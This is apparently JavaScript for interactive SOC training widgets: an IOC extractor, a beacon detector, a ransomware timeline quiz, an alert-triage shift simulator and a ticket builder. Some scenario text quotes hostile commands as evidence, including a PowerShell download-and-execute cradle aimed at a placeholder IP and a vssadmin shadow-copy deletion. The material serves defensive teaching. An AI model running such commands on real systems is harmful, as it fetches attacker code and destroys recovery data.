        'Return-Path: <bounces+42@em.acme-retail.com>',
        'Received: from o1.em.acme-retail.com (o1.em.acme-retail.com [198.51.100.25])',
        '    by mx1.acme-retail.com with ESMTPS; Tue, 2 Dec 2026 10:02:11 +0530',
        'Authentication-Results: mx1.acme-retail.com;',
        '    spf=pass smtp.mailfrom=em.acme-retail.com;',
        '    dkim=pass header.d=acme-retail.com header.s=s1;',
        '    dmarc=pass action=none header.from=acme-retail.com',
        'From: "Acme Payroll" <payroll@acme-retail.com>',
        'To: <r.kumar@acme-retail.com>',
        'Subject: November payslip is ready',
        'Message-ID: <a1b2c3@em.acme-retail.com>'],
        f: [
          [0, '✅', 'Return-Path is a subdomain of acme-retail.com', 'em.acme-retail.com aligns with acme-retail.com in relaxed alignment.'],
          [1, '✅', 'Sent from Acme\'s email service host', 'Matches the known sending provider.'],
          [4, '✅', 'SPF pass', 'For em.acme-retail.com.'],
          [5, '✅', 'DKIM pass for d=acme-retail.com', 'Signed by our own domain and unchanged in transit.'],
          [6, '✅', 'DMARC pass', 'SPF and DKIM both align with the visible From.']],
        v: 'Authentic: it really came from Acme\'s systems. That does not guarantee the content is safe (a compromised account sends authentic mail), but the sender is real.' }
    };
    let cur = 'bad';
    el.classList.add('widget');
    el.innerHTML = `${head('Email header analyzer', 'tap a finding')}<div class="w-row">${Object.entries(H).map(([k, v], j) => `<button class="w-btn ${j ? '' : 'on'}" data-k="${k}">${v.t}</button>`).join('')}</div><div class="hdr" id="hdL"></div><ul class="finds" id="hdF"></ul><div class="w-row"><button class="w-btn" id="hdV">Verdict</button></div><div class="osi-info" id="hdI">Tap a finding to highlight the header line it comes from.</div>`;
    const L = el.querySelector('#hdL'), F = el.querySelector('#hdF'), I = el.querySelector('#hdI');
    const draw = () => {
      const d = H[cur];
      L.innerHTML = d.lines.map((l, i) => `<div class="hdr-l" data-i="${i}">${esc(l)}</div>`).join('');
      F.innerHTML = d.f.map((f, j) => `<li><button data-j="${j}"><span>${f[1]}</span>${esc(f[2])}</button></li>`).join('');
      I.textContent = 'Tap a finding to highlight the header line it comes from.';
      F.querySelectorAll('button').forEach(b => b.onclick = () => { const f = d.f[+b.dataset.j]; L.querySelectorAll('.hdr-l').forEach(x => x.classList.toggle('hl', +x.dataset.i === f[0])); F.querySelectorAll('button').forEach(x => x.classList.toggle('on', x === b)); I.innerHTML = `${f[1]} <b>${esc(f[2])}.</b> ${esc(f[3])}`; });
    };
    el.querySelectorAll('[data-k]').forEach(b => b.onclick = () => { cur = b.dataset.k; el.querySelectorAll('[data-k]').forEach(x => x.classList.toggle('on', x === b)); draw(); });
    el.querySelector('#hdV').onclick = () => { I.innerHTML = `<b>Verdict:</b> ${esc(H[cur].v)}`; };
    draw();
  };

  /* 9. IOC extractor + defang / refang */
  const TLD = /\.(com|net|org|io|ru|cn|top|xyz|info|biz|in|co|uk|de|app|dev|site|online|shop|live|me|cc|tk|pw|club|cloud|link|click|zip|mov|su|ir|kp)$/i;
  const refang = s => s.replace(/hxxp/gi, m => m[0] === 'H' ? 'HTTP' : 'http').replace(/\[\.\]|\(\.\)|\{\.\}/g, '.').replace(/\[@\]|\[at\]/gi, '@').replace(/\[:\]\/\//g, '://');
  const extract = raw => {
    const s = refang(raw);
    const urls = [...new Set(s.match(/\bhttps?:\/\/[^\s"'<>]+/gi) || [])].map(u => u.replace(/[.,;)]+$/, ''));
    const emails = [...new Set(s.match(/\b[\w.+-]+@[\w-]+(?:\.[\w-]+)+\b/g) || [])];
    const ips = [...new Set((s.match(/\b(?:(?:25[0-5]|2[0-4]\d|1?\d?\d)\.){3}(?:25[0-5]|2[0-4]\d|1?\d?\d)\b/g) || []))];
    const sha256 = [...new Set(s.match(/\b[a-f0-9]{64}\b/gi) || [])];
    const sha1 = [...new Set(s.match(/\b[a-f0-9]{40}\b/gi) || [])];
    const md5 = [...new Set(s.match(/\b[a-f0-9]{32}\b/gi) || [])];
    const cves = [...new Set((s.match(/\bCVE-\d{4}-\d{4,7}\b/gi) || []).map(c => c.toUpperCase()))];
    const inside = d => urls.some(u => u.toLowerCase().includes(d.toLowerCase())) || emails.some(e => e.toLowerCase().endsWith(d.toLowerCase()));
    const domains = [...new Set((s.match(/\b(?:[a-z0-9-]+\.)+[a-z]{2,}\b/gi) || []).filter(d => TLD.test(d) && !inside(d)))];
    const urlHosts = [...new Set(urls.map(u => { try { return new URL(u).hostname; } catch (e) { return ''; } }).filter(h => h && !/^\d+\.\d+\.\d+\.\d+$/.test(h)))];
    return { 'URLs': urls, 'Domains': [...new Set([...domains, ...urlHosts])], 'IP addresses': ips, 'Email addresses': emails, 'SHA-256': sha256, 'SHA-1': sha1, 'MD5': md5, 'CVEs': cves };
  };
  const defang = (raw) => {
    const x = extract(raw); let s = refang(raw);
    const all = [...x['URLs'], ...x['Email addresses'], ...x['Domains'], ...x['IP addresses']].sort((a, b) => b.length - a.length);
    const map = {}; all.forEach((v, i) => { map[`\u0000${i}\u0000`] = v; s = s.split(v).join(`\u0000${i}\u0000`); });
    Object.entries(map).forEach(([k, v]) => { s = s.split(k).join(v.replace(/^http/i, m => m[0] === 'H' ? 'HXXP' : 'hxxp').replace(/\./g, '[.]').replace(/@/g, '[@]')); });
    return s;
  };
  W.ioc = el => {
    const SAMPLE = 'Threat report, 2 Dec 2026 (sample, TLP:CLEAR)\nPhishing emails came from security@micros0ft-support.com and linked to https://login-micros0ft.com/owa/auth.php\nThe payload was fetched from http://198.51.100.23/a.ps1 and then beaconed to 203.0.113.9 on 443 and to update-cdn.example.net\nDropped file SHA-256: 275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f\nMD5: 44d88612fea8a8f36de82e1278abb02f\nInitial access on the firewall used CVE-2024-3400.';
    const look = (k, v) => k === 'IP addresses' ? `<a href="https://www.abuseipdb.com/check/${encodeURIComponent(v)}" target="_blank" rel="noopener">AbuseIPDB</a> · <a href="https://www.virustotal.com/gui/ip-address/${encodeURIComponent(v)}" target="_blank" rel="noopener">VirusTotal</a>`
      : k === 'CVEs' ? `<a href="https://nvd.nist.gov/vuln/detail/${encodeURIComponent(v)}" target="_blank" rel="noopener">NVD</a>`
      : /SHA|MD5/.test(k) ? `<a href="https://www.virustotal.com/gui/file/${encodeURIComponent(v)}" target="_blank" rel="noopener">VirusTotal</a>`
      : k === 'Domains' ? `<a href="https://www.virustotal.com/gui/domain/${encodeURIComponent(v)}" target="_blank" rel="noopener">VirusTotal</a>` : '';
    el.classList.add('widget');
    el.innerHTML = `${head('IOC extractor and defanger', 'paste a report')}<textarea class="w-in ioc-in" id="ioT" rows="6" aria-label="Text with indicators"></textarea>
      <div class="w-row"><button class="w-btn on" id="ioE">Extract IOCs</button><button class="w-btn" id="ioD">Defang text</button><button class="w-btn" id="ioR">Refang text</button><button class="w-btn" id="ioC">Copy text</button><button class="w-btn" id="ioS">Load sample</button></div><div class="ioc-out" id="ioO"></div>
      <p class="w-small">Runs entirely in your browser. Lookup links open the public site in a new tab; only click them for indicators you are allowed to share.</p>`;
    const T = el.querySelector('#ioT'), O = el.querySelector('#ioO');
    T.value = SAMPLE;
    const run = () => {
      const x = extract(T.value), groups = Object.entries(x).filter(([, v]) => v.length);
      O.innerHTML = groups.length ? groups.map(([k, v]) => `<div class="ioc-g"><b>${k} <small>${v.length}</small></b><ul>${v.map(i => `<li><code>${esc(k === 'SHA-256' || k === 'SHA-1' || k === 'MD5' || k === 'CVEs' ? i : defang(i))}</code><span>${look(k, i)}</span></li>`).join('')}</ul></div>`).join('') : '<p class="w-small">No indicators found.</p>';
    };
    el.querySelector('#ioE').onclick = run;
    el.querySelector('#ioD').onclick = () => { T.value = defang(T.value); run(); };
    el.querySelector('#ioR').onclick = () => { T.value = refang(T.value); run(); };
    el.querySelector('#ioC').onclick = e => copy(T.value, e.target);
    el.querySelector('#ioS').onclick = () => { T.value = SAMPLE; run(); };
    run();
  };

  /* 10. Beaconing vs human traffic */
  W.beacon = el => {
    let mode = 'beacon', jitter = 10, ev = [];
    el.classList.add('widget');
    el.innerHTML = `${head('Spot the beacon', 'compare')}<div class="w-row"><button class="w-btn on" data-m="beacon">😈 Malware beacon</button><button class="w-btn" data-m="human">🙂 Human browsing</button><label class="w-small" id="bcJl">Jitter <input type="range" id="bcJ" min="0" max="60" value="10" aria-label="jitter percent"> <b id="bcJv">10%</b></label><button class="w-btn" id="bcN">New sample</button></div>
      <svg viewBox="0 0 600 110" class="bc" role="img" aria-label="Connections over one hour"><line x1="20" y1="70" x2="580" y2="70" stroke="currentColor" stroke-opacity=".3"/><g id="bcD"></g>${[0, 15, 30, 45, 60].map(m => `<text x="${20 + m / 60 * 560}" y="96" text-anchor="middle" font-size="11" fill="currentColor" opacity=".6">${m} min</text>`).join('')}</svg>
      <div class="w-out" id="bcS"></div>`;
    const D = el.querySelector('#bcD'), S = el.querySelector('#bcS'), J = el.querySelector('#bcJ');
    const gen = () => {
      ev = [];
      if (mode === 'beacon') { let t = 5 + Math.random() * 30; while (t < 3600) { ev.push(t); t += 60 * (1 + (Math.random() * 2 - 1) * jitter / 100); } }
      else { const n = 5 + Math.floor(Math.random() * 5); for (let i = 0; i < n; i++) { const st = Math.random() * 3500, k = 3 + Math.floor(Math.random() * 15); let t = st; for (let j = 0; j < k && t < 3600; j++) { ev.push(t); t += 1 + Math.random() * 25; } } ev.sort((a, b) => a - b); }
      const gaps = ev.slice(1).map((t, i) => t - ev[i]);
      const mean = gaps.reduce((a, b) => a + b, 0) / (gaps.length || 1);
      const sd = Math.sqrt(gaps.reduce((a, b) => a + (b - mean) ** 2, 0) / (gaps.length || 1));
      const cv = mean ? sd / mean : 0, reg = Math.max(0, Math.round((1 - cv) * 100));
      D.innerHTML = ev.map(t => `<rect x="${(20 + t / 3600 * 560).toFixed(1)}" y="38" width="2.2" height="30" rx="1" fill="${mode === 'beacon' ? 'var(--coral)' : 'var(--teal)'}"/>`).join('');
      S.textContent = `Connections in 1 hour: ${ev.length}\nAverage gap: ${mean.toFixed(1)} s   Spread (std dev): ${sd.toFixed(1)} s\nRegularity score: ${reg}%  →  ${reg >= 60 ? 'Machine-like rhythm. Looks like a beacon: check the process and the destination.' : reg >= 30 ? 'Somewhat regular. Could be a heavily jittered beacon or an app polling for updates.' : 'Bursty and random. Looks like a human (or a busy app).'}`;
    };
    el.querySelectorAll('[data-m]').forEach(b => b.onclick = () => { mode = b.dataset.m; el.querySelectorAll('[data-m]').forEach(x => x.classList.toggle('on', x === b)); el.querySelector('#bcJl').style.visibility = mode === 'beacon' ? '' : 'hidden'; gen(); });
    J.oninput = () => { jitter = +J.value; el.querySelector('#bcJv').textContent = jitter + '%'; gen(); };
    el.querySelector('#bcN').onclick = gen;
    gen();
  };

  /* 11. Ransomware timeline: where would you catch it? */
  W.ransom = el => {
    const S = [
      ['Day 1 · 09:12', 'Phishing .zip opened by an HR user', 'Email gateway: Resume_Priya.zip delivered. Sysmon 1: explorer.exe → wscript.exe resume.js', 'Email/attachment alert, script host started from a zip', 'One laptop re-imaged. Cost: tiny.', 'good'],
      ['Day 1 · 09:13', 'Malware starts beaconing', 'DNS + proxy: cdn-update.example.net (registered 3 days ago) every 60 s', 'Newly registered domain, beacon detection', 'One laptop + domain block. Cost: tiny.', 'good'],
      ['Day 2 · 01:40', 'Passwords dumped from memory', 'Sysmon 10: rundll32.exe opened lsass.exe. EDR: "Credential dumping"', 'EDR credential theft alert', 'Laptop + reset every password used on it. Cost: small.', 'good'],
      ['Day 2 · 02:05', 'Looks around the network', 'net group "Domain Admins" /domain, AdFind.exe, port 445 scan of 10.10.0.0/16', 'Discovery commands, internal scan alert', 'Same, plus check for other footholds. Cost: small.', 'ok'],
      ['Day 3 · 03:00', 'Moves to the file server as domain admin', '4624 type 3 from HR laptop to FS01 with a domain admin account; 7045 new service PSEXESVC', 'Admin logon from a workstation that never does admin work', 'Domain admin reset, two hosts rebuilt. Cost: medium.', 'ok'],
      ['Day 4 · 02:10', 'Steals 180 GB of data', 'rclone.exe on FS01, 180 GB outbound to cloud storage over 3 hours', 'Large outbound transfer, rclone execution', 'Data already gone: breach notification, legal, reputation. Cost: high.', 'bad'],
      ['Day 5 · 02:00', 'Deletes backups', 'vssadmin delete shadows /all /quiet on 40 servers; backup console login from an unknown IP', 'Shadow copy deletion, backup admin login', 'Restore only from offline backups; days of downtime. Cost: very high.', 'bad'],
      ['Day 5 · 02:30', 'Encrypts everything + ransom note', 'Thousands of files renamed *.lockd, README_RESTORE.txt everywhere, help desk phones ringing', 'Everyone notices. Too late.', 'Full ransomware incident: weeks of disruption and a ransom demand. Cost: severe.', 'bad']
    ];
    let pick = -1;
    el.classList.add('widget');
    el.innerHTML = `${head('Where would you have caught it?', 'tap a step')}<p class="w-small">A typical ransomware intrusion takes days. Tap a step to see the evidence it left, then raise the alarm where you think the SOC could have stopped it.</p><ol class="rw" id="rwL"></ol><div class="osi-info" id="rwI">Tap a step.</div><div class="w-row"><button class="w-btn on" id="rwA" disabled>🚨 Raise the alarm here</button></div><div class="w-out" id="rwO" hidden></div>`;
    const L = el.querySelector('#rwL'), I = el.querySelector('#rwI'), A = el.querySelector('#rwA'), O = el.querySelector('#rwO');
    L.innerHTML = S.map((s, i) => `<li><button data-i="${i}"><small>${s[0]}</small><b>${esc(s[1])}</b></button></li>`).join('');
    L.querySelectorAll('button').forEach(b => b.onclick = () => { pick = +b.dataset.i; const s = S[pick]; L.querySelectorAll('button').forEach(x => x.classList.toggle('on', x === b)); I.innerHTML = `<b>Evidence:</b> ${esc(s[2])}<br><b>Alert that could fire:</b> ${esc(s[3])}`; A.disabled = false; });
    A.onclick = () => {
      if (pick < 0) return; const s = S[pick];
      L.querySelectorAll('li').forEach((li, i) => { li.className = i < pick ? 'past' : i === pick ? 'stop ' + s[5] : 'saved'; });
      O.hidden = false;
      O.textContent = `Stopped at step ${pick + 1}: ${s[1]}.\n${s[4]}\n${pick <= 2 ? 'Excellent. This is what good L1 triage buys the company.' : pick <= 4 ? 'Decent, but the attacker had admin rights by now. Earlier alerts existed: which ones would you have escalated?' : 'Most of the damage is done. Scroll back: every earlier step left evidence a SOC could have acted on.'}`;
    };
  };

  /* 12. Shift simulator */
  W.shift = el => {
    const Q = [
      { id: 'A-1041', t: '02:16', sev: 'High', src: 'SIEM', title: 'Brute force, then a successful login', sum: '38 failed sign-ins for r.kumar@acme-retail.com from 203.0.113.77, then a success at 02:14.',
        ev: [['IP reputation', 'AbuseIPDB: reported 1,204 times for brute force. A rented VPS abroad. GreyNoise: mass scanner.'], ['User history', 'r.kumar normally signs in from the Coimbatore office, 09:00-18:30. Never from this country.'], ['After the login', 'Mailbox audit: a new inbox rule forwards every email containing "invoice" to an external Gmail address, created 3 minutes after the login.'], ['MFA log', 'MFA satisfied by SMS at 02:14. SIM swap or a mistaken approval: L2 will need to check.']],
        v: 'tp', act: ['Email r.kumar to ask if it was them', 'Revoke sessions, remove the forwarding rule, reset the password per playbook, escalate', 'Close it: MFA passed'], a: 1,
        why: 'Failures then success from a bad IP at night, followed by a forwarding rule = account takeover heading for invoice fraud. Emailing the user writes to a mailbox the attacker controls.' },
      { id: 'A-1042', t: '08:57', sev: 'Medium', src: 'Entra ID', title: 'Impossible travel: Chennai → Frankfurt in 15 min', sum: 'priya.s signed in from Chennai at 08:41 and from Frankfurt at 08:56.',
        ev: [['IP owner', 'The Frankfurt IP 198.51.100.10 is the company\'s secure web gateway egress, listed in the asset register.'], ['Device', 'Same compliant laptop (device ID matches), same browser.'], ['MFA', 'Number-matching MFA approved on her registered phone both times.'], ['Rule history', 'This rule fired 14 times this week, always for users behind the gateway.']],
        v: 'fp', why: 'Nobody travelled; the second sign-in exited through the company\'s own gateway. False positive. Ask detection engineering to exclude the egress IPs.' },
      { id: 'A-1043', t: '03:41', sev: 'Low', src: 'IDS', title: 'Internal port scan from 10.10.5.20', sum: '10.10.5.20 touched 1,000+ ports on 250 hosts between 01:05 and 03:40.',
        ev: [['Asset owner', 'CMDB: 10.10.5.20 = VULN-SCAN-01, the security team\'s OpenVAS / Nessus scanner.'], ['Change calendar', 'Weekly authenticated scan: Tuesdays 01:00-04:00. Today is Tuesday.'], ['Other activity', 'No logins, no other alerts from this host.']],
        v: 'btp', why: 'A real scan, authorised and inside its window: benign true positive. Suggest suppressing this rule for the scanner during its window only.' },
      { id: 'A-1044', t: '09:04', sev: 'High', src: 'EDR', title: 'Word spawned encoded PowerShell', sum: 'FIN-LT-042 (a.menon): WINWORD.EXE → powershell.exe -nop -w hidden -enc SQBFAFgA…',
        ev: [['Decode the command', 'IEX (New-Object Net.WebClient).DownloadString(\'http://198.51.100.23/a.ps1\'): download a script and run it in memory.'], ['Network', '198.51.100.23:80 answered, 48 KB downloaded. Since then: HTTPS to 203.0.113.9 every 60 s.'], ['Email', 'a.menon opened "Invoice_Nov.docm" from an external sender 4 minutes earlier.'], ['Other hosts', 'Two colleagues received the same email. No execution on their laptops yet.']],
        v: 'tp', act: ['Isolate FIN-LT-042 with EDR, then escalate', 'Uninstall Microsoft Office from the laptop', 'Ask a.menon to restart the laptop'], a: 0,
        why: 'Macro → encoded PowerShell → download → beaconing = initial access with live C2. Isolate first, then purge the email from the two other mailboxes.' },
      { id: 'A-1045', t: '09:15', sev: 'Medium', src: 'User report', title: 'Phishing reported: "Your mailbox is full"', sum: 'An employee reported "IT Support" <it-support@acme-helpdesk.co> asking them to "increase storage".',
        ev: [['Headers', 'SPF passes for acme-helpdesk.co (attacker-owned, registered 2 days ago). DKIM none. Not our domain.'], ['URL', 'URLScan: a fake Microsoft 365 login page that posts passwords to a PHP form.'], ['Message trace', '23 employees received it. Proxy: 2 opened the link, 1 submitted the form.'], ['Sign-ins', 'For the user who submitted: a sign-in attempt from 203.0.113.140 five minutes later, blocked by MFA.']],
        v: 'tp', act: ['Reply-all to warn everyone', 'Purge it from all 23 mailboxes, block the domain and URL, reset the submitter\'s password', 'Nothing: MFA blocked it'], a: 1,
        why: 'Confirmed credential phishing with a victim. MFA saved the day once, but the password is burned and the email is still sitting in 22 inboxes.' },
      { id: 'A-1046', t: '09:18', sev: 'High', src: 'Antivirus', title: 'Mimikatz detected and quarantined', sum: 'Defender quarantined mimikatz.exe on SEC-LAB-07 (user j.dsouza).',
        ev: [['Host', 'SEC-LAB-07 sits in the security team\'s isolated lab network.'], ['Ticket', 'RT-2026-11: approved red-team exercise this week; scope lists SEC-LAB-07.'], ['Confirmation', 'You phoned the red-team lead on the directory number: they confirm the test at 09:18.'], ['Spread', 'No other host has seen this file hash.']],
        v: 'btp', why: 'A real hacking tool, but authorised and confirmed independently (ticket + call to a known number). Benign true positive; quote the ticket ID when closing.' },
      { id: 'A-1047', t: '23:41', sev: 'High', src: 'Proxy / DLP', title: '4.2 GB uploaded to personal cloud storage', sum: 'k.rao (HR) uploaded 4.2 GB to a personal cloud storage site last night.',
        ev: [['HR feed', 'k.rao resigned last week. Last working day: Friday.'], ['File access', '1,400 files read from the "Salaries_2026" share between 23:05 and 23:35. Daily average: 30.'], ['Device', 'A personal sync app was installed yesterday at 22:50.'], ['Business reason', 'No ticket or manager request for moving HR data out.']],
        v: 'tp', act: ['Message k.rao and ask why', 'Escalate quietly to L2 with the evidence and block the upload destination', 'Delete the files from the share'], a: 1,
        why: 'Leaver + bulk access + personal cloud + night time = insider data theft. Never tip off the user; HR and legal lead the next steps.' },
      { id: 'A-1048', t: '09:30', sev: 'Medium', src: 'SIEM', title: 'Brute force against svc_sql', sum: 'svc_sql: about 30 failed logons every 5 minutes since 18:00 yesterday, all from APP-SRV-03.',
        ev: [['Source', 'APP-SRV-03 is the payroll application server that uses svc_sql.'], ['Change log', 'CHG-5530: svc_sql password rotated yesterday at 17:55.'], ['Failure code', '4625 Sub Status 0xC000006A (wrong password), logon type 3.'], ['Other sources', 'No failures from anywhere else, no successes from anywhere else.']],
        v: 'btp', why: 'The app still uses the old password after the rotation. Real failures, no attacker. Close and tell the app owner to update the stored credential before the account locks.' },
      { id: 'A-1049', t: '09:33', sev: 'Medium', src: 'WAF', title: 'SQL injection attempt on /search', sum: 'Signature "SQLi: UNION with quote" on GET /search?q=O\'Brien union jack flag',
        ev: [['Request', 'Home broadband IP, normal browser, came from the site\'s own search box.'], ['Response', '200 OK, normal size, 3 flag products listed.'], ['Session', 'Normal shopping before and after: added to cart, paid.'], ['Pattern', 'No other quotes, comments or SQL keywords from this visitor.']],
        v: 'fp', why: 'A shopper searched for an O\'Brien union jack flag. The apostrophe plus "union" matched the signature. False positive; suggest the rule require real SQL syntax.' }
    ];
    const SEVC = { High: 'coral', Medium: 'amber', Low: 'teal' };
    let st;
    const reset = () => { st = { cur: null, mins: 0, res: {}, seen: {} }; draw(); };
    el.classList.add('widget');
    el.innerHTML = `${head('Your shift at Acme Retail', 'simulator')}<div class="sh-top" id="shT"></div><div class="sh"><ol class="sh-q" id="shQ"></ol><div class="sh-d" id="shD"></div></div>`;
    const T = el.querySelector('#shT'), QL = el.querySelector('#shQ'), D = el.querySelector('#shD');
    const clock = () => { const m = 9 * 60 + st.mins; return `${String(Math.floor(m / 60)).padStart(2, '0')}:${String(m % 60).padStart(2, '0')}`; };
    const score = () => Object.values(st.res).reduce((a, r) => a + r.pts, 0);
    const top = () => { const n = Object.keys(st.res).length; T.innerHTML = `<span>🕘 Shift clock <b>${clock()}</b></span><span>Done <b>${n}/${Q.length}</b></span><span>Score <b>${score()}</b></span>`; };
    const draw = () => {
      top();
      QL.innerHTML = Q.map((a, i) => { const r = st.res[a.id]; return `<li><button data-i="${i}" class="${st.cur === i ? 'on' : ''} ${r ? 'done' : ''}"><span class="sev c-${SEVC[a.sev]}">${a.sev}</span><b>${esc(a.title)}</b><small>${a.id} · ${a.src} · ${a.t}${r ? ` · ${r.ok ? '✅' : r.miss ? '🚨' : '❌'}` : ''}</small></button></li>`; }).join('');
      QL.querySelectorAll('button').forEach(b => b.onclick = () => { st.cur = +b.dataset.i; draw(); if (innerWidth < 900) D.scrollIntoView({ behavior: 'smooth', block: 'start' }); });
      if (Object.keys(st.res).length === Q.length) return report();
      if (st.cur === null) { D.innerHTML = `<div class="sh-empty"><b>Good morning, analyst.</b><p>It is 09:00 and the overnight queue has ${Q.length} alerts. Pick one from the list. Check evidence (each check costs 3 minutes of shift time), then decide.</p><p class="w-small">Tip: work High severity first.</p></div>`; return; }
      const a = Q[st.cur], r = st.res[a.id], seen = st.seen[a.id] || (st.seen[a.id] = []);
      D.innerHTML = `<div class="sh-h"><span class="sev c-${SEVC[a.sev]}">${a.sev}</span><b>${esc(a.title)}</b><small>${a.id} · source ${a.src} · fired ${a.t}</small></div><p>${esc(a.sum)}</p>
        <div class="sh-ev"><b class="w-small">Evidence to check</b><div class="w-row">${a.ev.map((e, j) => `<button class="w-btn ${seen.includes(j) ? 'on' : ''}" data-e="${j}" ${r ? 'disabled' : ''}>🔍 ${esc(e[0])}</button>`).join('')}</div><ul>${seen.map((j, n) => `<li class="${st.fresh && n === seen.length - 1 ? 'fade' : ''}"><b>${esc(a.ev[j][0])}:</b> ${esc(a.ev[j][1])}</li>`).join('')}</ul></div>
        ${r ? feedback(a, r) : `<div class="sh-act"><b class="w-small">Your decision</b><div class="w-row"><button class="w-btn" data-v="fp">Close: false positive</button><button class="w-btn" data-v="btp">Close: benign (expected)</button><button class="w-btn sh-esc" data-v="tp">Escalate: true positive</button></div><div id="shX"></div></div>`}`;
      st.fresh = false;
      D.querySelectorAll('[data-e]').forEach(b => b.onclick = () => { const j = +b.dataset.e; if (!seen.includes(j)) { seen.push(j); st.mins += 3; st.fresh = true; } draw(); });
      D.querySelectorAll('[data-v]').forEach(b => b.onclick = () => {
        const v = b.dataset.v;
        if (v === 'tp' && a.act) {
          D.querySelectorAll('[data-v]').forEach(x => { x.disabled = true; x.classList.toggle('on', x === b); });
          const X = D.querySelector('#shX');
          X.innerHTML = `<p><b>What is your first action?</b></p><div class="opts">${a.act.map((o, k) => `<button class="opt" data-k="${k}">${esc(o)}</button>`).join('')}</div>`;
          X.querySelectorAll('[data-k]').forEach(o => o.onclick = () => decide(a, v, +o.dataset.k));
        } else decide(a, v, null);
      });
      D.querySelector('[data-next]')?.addEventListener('click', () => { const nx = Q.findIndex(x => !st.res[x.id]); st.cur = nx < 0 ? null : nx; draw(); });
    };
    const decide = (a, v, k) => {
      st.mins += 2;
      const ev = (st.seen[a.id] || []).length;
      let pts = 0, ok = v === a.v, miss = a.v === 'tp' && v !== 'tp', noisy = a.v !== 'tp' && v === 'tp', label = false;
      if (ok) pts += 10; else if (miss) pts -= 15; else if (noisy) pts -= 3; else { pts += 6; label = true; }
      pts += ev >= 2 ? 2 : -2;
      const actOk = k !== null && a.act ? k === a.a : null;
      if (actOk) pts += 5;
      st.res[a.id] = { v, ok, miss, noisy, label, ev, k, actOk, pts };
      draw();
    };
    const feedback = (a, r) => `<div class="sh-fb ${r.ok ? 'good' : r.miss ? 'bad' : 'meh'}"><b>${r.ok ? '✅ Correct verdict' : r.miss ? '🚨 Missed attack: this was a true positive' : r.noisy ? '🟡 Noisy escalation: this was not an attack' : '🟡 Right to close, wrong label'}</b> <span class="chip">${r.pts >= 0 ? '+' : ''}${r.pts} pts</span>
      <p>Correct answer: <b>${VNAME[a.v]}</b>. ${esc(a.why)}</p>${a.act ? `<p>First action: ${r.actOk === true ? '✅' : r.actOk === false ? '❌' : '—'} best was <b>${esc(a.act[a.a])}</b>.</p>` : ''}${r.ev < 2 ? '<p>⚠️ You decided after checking fewer than 2 pieces of evidence.</p>' : ''}<button class="w-btn on" data-next>Next alert ▶</button></div>`;
    const report = () => {
      const s = score(), max = Q.length * 12 + Q.filter(a => a.act).length * 5, pct = Math.max(0, Math.round(s / max * 100));
      const missed = Q.filter(a => st.res[a.id].miss).length, noisy = Q.filter(a => st.res[a.id].noisy).length;
      let best = 0; try { best = +localStorage.getItem('ceh-atlas-shift') || 0; if (pct > best) localStorage.setItem('ceh-atlas-shift', pct); } catch (e) {}
      const grade = missed ? 'A real attack slipped through. In a real SOC that is the one thing that cannot happen: re-read SOC 1.2 and replay.' : pct >= 85 ? 'Excellent shift. You would be trusted to work nights alone. 🏆' : pct >= 65 ? 'Solid L1 shift. Check more evidence before deciding to climb higher.' : 'Getting there. Replay and use the evidence buttons more.';
      D.innerHTML = `<div class="sh-rep"><h3>Shift report</h3><p>Finished at <b>${clock()}</b> · score <b>${s}/${max}</b> (${pct}%) · missed attacks <b>${missed}</b> · noisy escalations <b>${noisy}</b>${best ? ` · your best ${Math.max(best, pct)}%` : ''}</p><p>${grade}</p>
        <div class="tbl-wrap"><table><thead><tr><th>Alert</th><th>You</th><th>Correct</th><th>Pts</th></tr></thead><tbody>${Q.map(a => { const r = st.res[a.id]; return `<tr><td>${esc(a.title)}</td><td>${VNAME[r.v]}</td><td>${VNAME[a.v]}</td><td>${r.pts}</td></tr>`; }).join('')}</tbody></table></div>
        <div class="w-row" style="margin-top:10px"><button class="w-btn on" id="shR">Start a new shift</button></div></div>`;
      D.querySelector('#shR').onclick = reset;
    };
    reset();
  };

  /* 13. Ticket builder */
  W.ticket = el => {
    const F = [['alert', 'Alert name', 'Successful RDP login after brute force'], ['who', 'Who / what / where / when', 'svc_backup · FIN-SRV-02 · from 203.0.113.77 (VPS) · 02:14-02:31 UTC'], ['evidence', 'Evidence', '4625 ×412 (0xC000006A) → 4624 type 10 → 4720 helpdesk2 → 4732 Administrators. AbuseIPDB 100% confidence.'], ['actions', 'Actions taken', 'Host isolated via EDR at 02:40 UTC. IP blocked on the firewall.'], ['ask', 'Ask / recommendation', 'Confirm scope on other servers; disable svc_backup and helpdesk2; decide on password resets.'], ['iocs', 'IOCs (auto-defanged)', '203.0.113.77, http://198.51.100.23/a.ps1']];
    el.classList.add('widget');
    el.innerHTML = `${head('Ticket builder', 'fill and copy')}<div class="tk">${F.map(f => `<label><span>${f[1]}</span><textarea class="w-in" data-f="${f[0]}" rows="${f[0] === 'alert' ? 1 : 2}">${esc(f[2])}</textarea></label>`).join('')}
      <div class="w-row"><label class="w-small">Verdict <select class="w-in" id="tkV"><option value="tp">True positive</option><option value="btp">Benign true positive</option><option value="fp">False positive</option></select></label><label class="w-small">Severity <select class="w-in" id="tkS"><option>P1</option><option selected>P2</option><option>P3</option><option>P4</option></select></label><button class="w-btn" id="tkC">Copy ticket</button></div></div><pre class="w-out" id="tkO"></pre>`;
    const O = el.querySelector('#tkO');
    const val = k => el.querySelector(`[data-f="${k}"]`).value.trim();
    const df = defang;
    const build = () => { O.textContent = `[${el.querySelector('#tkS').value}] ${val('alert')}\nVerdict: ${VNAME[el.querySelector('#tkV').value]}\n\nWho / what / where / when:\n${val('who')}\n\nEvidence:\n${val('evidence')}\n\nActions taken:\n${val('actions')}\n\nAsk / recommendation:\n${val('ask')}\n\nIOCs (defanged):\n${df(val('iocs'))}`; };
    el.querySelectorAll('textarea, select').forEach(x => x.oninput = x.onchange = build);
    el.querySelector('#tkC').onclick = e => copy(O.textContent, e.target);
    build();
  };
})();
